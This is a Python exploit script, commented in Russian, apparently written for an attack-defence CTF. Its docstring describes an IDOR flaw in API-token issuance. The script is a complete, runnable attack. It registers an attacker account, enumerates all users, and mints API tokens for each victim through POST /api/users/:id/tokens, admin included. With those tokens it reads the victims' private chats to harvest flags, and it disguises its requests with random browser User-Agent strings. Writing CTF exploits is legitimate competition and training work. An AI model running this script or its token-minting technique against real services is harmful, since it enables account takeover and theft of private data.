#!/usr/bin/env python3
"""Уязвимость V3: перечисление пользователей и IDOR при выпуске API-токенов.

Мисконфигурация доступа: GET /api/users возвращает список всех учётных записей
любому авторизованному, а POST /api/users/:id/tokens выпускает API-токен для
пользователя из URL, не проверяя, что вызывающий — это он сам. Такой токен
работает как полноценная сессия своего владельца.

Эксплуатация: регистрируемся, забираем список id, выпускаем токен за жертву
(в том числе за admin), читаем чужие диалоги и вытаскиваем флаги.

Использование: ./sploit_3_idor_token.py <host> [--port 30300]
"""
from __future__ import annotations

import argparse
import http.client
import json
import re
import secrets
import sys

FLAG_PATTERNS = [
    re.compile(r"\bZ[A-Z0-9]{28,30}="),
    re.compile(r"\b[A-Z0-9]{31}="),
    re.compile(r"\b[A-Za-z0-9_]{2,10}\{[A-Za-z0-9_+\-]{6,}\}"),
]


try:
    from fake_useragent import UserAgent
except ImportError:
    UserAgent = None

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

_UA = None


def user_agent():
    global _UA
    if _UA is None:
        if UserAgent is not None:
            try:
                _UA = UserAgent().random
            except Exception:
                _UA = ""
        if not _UA:
            import random as _random

            _UA = _random.choice(FALLBACK_UAS)
    return _UA

def extract_flags(text):
    found = set()
    for pattern in FLAG_PATTERNS:
        found.update(pattern.findall(text))
    return found


def api(host, port, method, path, body=None, token=None, timeout=10.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    headers = {"User-Agent": user_agent(), "Accept": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    payload = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        payload = json.dumps(body).encode()
    try:
        conn.request(method, path, payload, headers)
        resp = conn.getresponse()
        raw = resp.read()
        status = resp.status
    finally:
        conn.close()
    try:
        data = json.loads(raw)
    except ValueError:
        data = raw.decode("utf-8", "replace")
    return status, data


def register_and_login(host, port, username, password="password123"):
    api(host, port, "POST", "/api/auth/register", {"username": username, "password": password})
    status, data = api(host, port, "POST", "/api/auth/login", {"username": username, "password": password})
    if status != 200 or not isinstance(data, dict) or not data.get("token"):
        raise SystemExit(f"не удалось войти: HTTP {status} {data}")
    return data["token"]


def dump_chats(host, port, token):
    flags = set()
    status, chats = api(host, port, "GET", "/api/chats", token=token)
    if status != 200 or not isinstance(chats, dict):
        return flags
    for chat in chats.get("chats", []):
        chat_id = chat.get("id")
        if not chat_id:
            continue
        st, data = api(host, port, "GET", f"/api/chats/{chat_id}", token=token)
        if st == 200 and isinstance(data, dict):
            for message in data.get("messages", []):
                flags |= extract_flags(message.get("content") or "")
    return flags


def main() -> int:
    parser = argparse.ArgumentParser(description="IDOR: выпуск API-токена за любого пользователя")
    parser.add_argument("host", help="IP или домен атакуемой команды")
    parser.add_argument("--port", type=int, default=30300)
    args = parser.parse_args()
    host, port = args.host, args.port

    attacker = "atk_" + secrets.token_hex(4)
    token = register_and_login(host, port, attacker)
    print(f"[+] зарегистрирован атакующий {attacker}")

    status, data = api(host, port, "GET", "/api/users", token=token)
    if status != 200 or not isinstance(data, dict):
        print(f"[!] не удалось получить список пользователей: HTTP {status} {data}", file=sys.stderr)
        return 1
    users = data.get("users", [])
    print(f"[+] найдено пользователей: {len(users)}: " + ", ".join(u.get("username", "?") for u in users))

    flags = set()
    for user in users:
        uid, uname = user.get("id"), user.get("username")
        if not uid:
            continue
        st, minted = api(host, port, "POST", f"/api/users/{uid}/tokens", {"name": "pwn"}, token=token)
        if st != 201 or not isinstance(minted, dict) or not minted.get("token"):
            print(f"    [-] токен для {uname} не выпущен: HTTP {st}")
            continue
        print(f"    [+] выпущен API-токен для {uname} ({uid})")
        stolen = dump_chats(host, port, minted["token"])
        if stolen:
            print(f"        -> флагов у {uname}: {len(stolen)}")
        flags |= stolen

    print(f"\n[+] извлечено флагов: {len(flags)}")
    for flag in sorted(flags):
        print(flag, flush=True)
    return 0 if flags else 2


if __name__ == "__main__":
    raise SystemExit(main())
